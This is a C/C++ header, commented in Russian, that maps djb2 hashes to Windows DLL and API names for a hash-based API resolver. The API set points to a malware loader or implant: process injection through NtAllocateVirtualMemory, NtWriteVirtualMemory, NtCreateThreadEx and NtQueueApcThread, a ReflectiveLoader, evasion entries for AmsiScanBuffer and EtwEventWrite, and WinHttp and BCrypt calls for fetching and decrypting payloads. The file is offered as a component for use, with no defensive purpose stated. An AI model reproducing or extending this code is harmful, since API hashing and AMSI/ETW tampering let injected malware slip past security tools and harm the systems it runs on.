#pragma once

#include <windows.h>

typedef HANDLE (WINAPI* pCreateThread)(
    LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
// ============================================
// Хеши сгенерированы через djb2
// Скопируй этот блок в api_resolver/resolver.h
// ============================================

// --- DLL ---
#define H_KERNEL32_DLL                           0x7040EE75 // kernel32.dll
#define H_WINHTTP_DLL                            0x920E337D // winhttp.dll
#define H_BCRYPT_DLL                             0x730076C3 // bcrypt.dll
#define H_CRYPT32_DLL                            0x12956686 // crypt32.dll
#define H_NTDLL_DLL                              0x22D3B5ED // ntdll.dll
#define H_USER32_DLL                             0x5A6BD3F3 // user32.dll
#define H_ADVAPI32_DLL                           0x67208A49 // advapi32.dll

// --- KERNEL32 ---
#define H_LOADLIBRARYW                           0x06663971 // LoadLibraryW
#define H_LOADLIBRARYA                           0x0666395B // LoadLibraryA
#define H_GETCURRENTTHREAD                       0x9D640920 // GetCurrentThread
#define H_GETTHREADCONTEXT                       0xFD705422 // GetThreadContext
#define H_SETTHREADCONTEXT                       0x8FEE1AAE // SetThreadContext
#define H_GETPROCADDRESS                         0x82172F7F // GetProcAddress
#define H_CREATETHREAD                           0xE819B491 // CreateThread
#define H_WAITFORSINGLEOBJECT                    0xDA18E23A // WaitForSingleObject
#define H_CLOSEHANDLE                            0x2EAC8647 // CloseHandle
#define H_OPENPROCESS                            0xBC153E16 // OpenProcess
#define H_GETEXITCODETHREAD                      0x419E74D2 // GetExitCodeThread
#define H_VIRTUALFREE                            0x1238036E // VirtualFree
#define H_CREATETOOLHELP32SNAPSHOT               0x8EB2CEF5 // CreateToolhelp32Snapshot
#define H_PROCESS32FIRSTW                        0x95229348 // Process32FirstW
#define H_PROCESS32NEXTW                         0xFD51A8DF // Process32NextW
#define H_CREATEPROCESSW                         0x9EF6FE8F // CreateProcessW
#define H_TERMINATEPROCESS                       0x869B5BAD // TerminateProcess
#define H_RESUMETHREAD                           0xDD26EAAE // ResumeThread
#define H_WAITFORDEBUGEVENT                      0x892CE42A // WaitForDebugEvent
#define H_CONTINUEDEBUGEVENT                     0xDE526D53 // ContinueDebugEvent
#define H_DEBUGACTIVEPROCESSSTOP                 0xDEE5880D // DebugActiveProcessStop
#define H_ADDVECTOREDEXCEPTIONHANDLER            0xAA100957 // AddVectoredExceptionHandler
#define H_REMOVEVECTOREDEXCEPTIONHANDLER         0xFED69FFC // RemoveVectoredExceptionHandler

// --- WINHTTP ---
#define H_WINHTTPOPEN                            0x92320A45 // WinHttpOpen
#define H_WINHTTPCONNECT                         0x252835DD // WinHttpConnect
#define H_WINHTTPOPENREQUEST                     0x6147F64E // WinHttpOpenRequest
#define H_WINHTTPSENDREQUEST                     0x28143726 // WinHttpSendRequest
#define H_WINHTTPRECEIVERESPONSE                 0x766AB9A5 // WinHttpReceiveResponse
#define H_WINHTTPREADDATA                        0x813B7169 // WinHttpReadData
#define H_WINHTTPCLOSEHANDLE                     0x580FC555 // WinHttpCloseHandle
#define H_WINHTTPSETOPTION                       0xEE44B578 // WinHttpSetOption

// --- CRYPT32 ---
#define H_CRYPTBINARYTOSTRINGA                   0x50502017 // CryptBinaryToStringA
#define H_CRYPTSTRINGTOBINARYA                   0xE4237217 // CryptStringToBinaryA

// --- BCRYPT ---
#define H_BCRYPTOPENALGORITHMPROVIDER            0x82A5587D // BCryptOpenAlgorithmProvider
#define H_BCRYPTCLOSEALGORITHMPROVIDER           0xF873D261 // BCryptCloseAlgorithmProvider
#define H_BCRYPTSETPROPERTY                      0xFEB6DF6A // BCryptSetProperty
#define H_BCRYPTGENERATESYMMETRICKEY             0xB2D00BCA // BCryptGenerateSymmetricKey
#define H_BCRYPTDESTROYKEY                       0xEBFBE94C // BCryptDestroyKey
#define H_BCRYPTDECRYPT                          0x12A01C94 // BCryptDecrypt

// --- NTDLL ---
#define H_NTALLOCATEVIRTUALMEMORY                0xC66D2FCC // NtAllocateVirtualMemory
#define H_NTWRITEVIRTUALMEMORY                   0x1423FC12 // NtWriteVirtualMemory
#define H_NTPROTECTVIRTUALMEMORY                 0x191EC748 // NtProtectVirtualMemory
#define H_NTCREATETHREADEX                       0x41F2B1B0 // NtCreateThreadEx
#define H_NTQUEUEAPCTHREAD                       0x9D4046B8 // NtQueueApcThread
#define H_ETWEVENTWRITE                          0x941F3482 // EtwEventWrite
#define H_NTCLOSE                                0x2D18BB7D // NtClose
#define H_NTDELAYEXECUTION                       0x888318AA // NtDelayExecution
#define H_RTLADDVECTOREDEXCEPTIONHANDLER         0xFAB53C49 // RtlAddVectoredExceptionHandler
#define H_RTLREMOVEVECTOREDEXCEPTIONHANDLER      0xE54B45AE // RtlRemoveVectoredExceptionHandler

// --- OTHER ---
#define H_REFLECTIVELOADER                       0x78147205 // ReflectiveLoader
#define H_AMSISCANBUFFER                         0x5DFB3DEE // AmsiScanBuffer


      


typedef PVOID (WINAPI *pAddVectoredExceptionHandler)(ULONG, PVECTORED_EXCEPTION_HANDLER);
    

typedef ULONG (WINAPI *pRemoveVectoredExceptionHandler)(PVOID);
 

 
typedef HANDLE (WINAPI *pGetCurrentThread)();
 

typedef BOOL (WINAPI *pGetThreadContext)(HANDLE, LPCONTEXT);
     

 
 

PVOID GetExportByHash(PVOID moduleBase, DWORD funcHash);
PVOID GetModuleBaseByHash(DWORD moduleHash, bool searchFullPath = false);